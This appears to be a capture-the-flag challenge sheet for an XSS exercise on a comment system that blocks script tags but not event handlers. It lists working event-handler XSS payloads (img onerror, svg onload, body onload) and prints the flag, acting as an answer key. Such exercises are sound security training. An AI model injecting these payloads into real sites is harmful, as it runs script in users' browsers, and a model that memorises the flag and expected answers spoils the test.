# Challenge 3: XSS Playground

## Description
A simple comment system lets users post messages. But it's vulnerable to XSS!

## Objective
Trigger an `alert(1)` using a Cross-Site Scripting (XSS) payload to reveal the flag.

## Hints
- Try `<img src=x onerror=alert(1)>`
- `<svg onload=alert(1)>` also works
- `<body onload=alert(1)>`
- The system blocks `<script>` but not event handlers

## Flag
`CTF{xss_1s_r34l}`

## Expected Payloads
```html
<img src=x onerror=alert(1)>
<svg onload=alert(1) xmlns="http://www.w3.org/2000/svg"></svg>
<body onload=alert(1)>